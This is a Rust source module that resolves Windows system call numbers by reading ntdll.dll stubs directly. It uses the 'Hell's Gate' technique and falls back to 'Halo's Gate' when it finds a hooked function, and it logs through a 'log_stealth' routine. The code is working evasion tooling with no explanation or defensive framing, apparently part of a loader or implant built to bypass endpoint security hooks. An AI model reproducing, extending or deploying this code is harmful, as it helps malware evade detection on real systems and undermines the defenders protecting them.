#![allow(dead_code)]

use std::ffi::CString;
use windows::core::PCSTR;
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};

use crate::logger::{log_info, log_stealth, log_warn};

const STUB_PREFIX: [u8; 4] = [0x4C, 0x8B, 0xD1, 0xB8];
const JMP_HOOK: u8 = 0xE9;

pub fn resolve_ssn(func_name: &str) -> Option<u32> {
    unsafe {
        let ntdll_cstr = CString::new("ntdll.dll").ok()?;
        let h_ntdll = GetModuleHandleA(PCSTR(ntdll_cstr.as_ptr() as *const u8)).ok()?;

        let name_cstr = CString::new(func_name).ok()?;
        let func_addr = GetProcAddress(h_ntdll, PCSTR(name_cstr.as_ptr() as *const u8))?;
        let addr = func_addr as *const u8;

        let first4 = std::slice::from_raw_parts(addr, 4);
        if first4 == STUB_PREFIX {
            let ssn_bytes = std::slice::from_raw_parts(addr.add(4), 4);
            let ssn =
                u32::from_le_bytes([ssn_bytes[0], ssn_bytes[1], ssn_bytes[2], ssn_bytes[3]]);
            log_stealth(&format!("SSN({}) = {:#X} (Hell's Gate)", func_name, ssn));
            return Some(ssn);
        }

        if *addr == JMP_HOOK {
            log_warn(&format!(
                "{} appears hooked; trying Halo's Gate",
                func_name
            ));
            if let Some(ssn) = halo_gate(addr) {
                log_stealth(&format!("SSN({}) = {:#X} (Halo's Gate)", func_name, ssn));
                return Some(ssn);
            }
        }

        log_info(&format!("SSN({}) could not be resolved", func_name));
        None
    }
}

unsafe fn halo_gate(hooked_addr: *const u8) -> Option<u32> {
    let func_start = hooked_addr as usize;

    for delta in 1..=64usize {
        let down = func_start.wrapping_sub(delta * 32);
        if let Some(ssn) = try_read_stub(down as *const u8) {
            return Some(ssn.wrapping_add(delta as u32));
        }

        let up = func_start.wrapping_add(delta * 32);
        if let Some(ssn) = try_read_stub(up as *const u8) {
            return Some(ssn.saturating_sub(delta as u32));
        }
    }

    None
}

unsafe fn try_read_stub(addr: *const u8) -> Option<u32> {
    let first4 = std::slice::from_raw_parts(addr, 4);
    if first4 == STUB_PREFIX {
        let ssn_bytes = std::slice::from_raw_parts(addr.add(4), 4);
        Some(u32::from_le_bytes([
            ssn_bytes[0],
            ssn_bytes[1],
            ssn_bytes[2],
            ssn_bytes[3],
        ]))
    } else {
        None
    }
}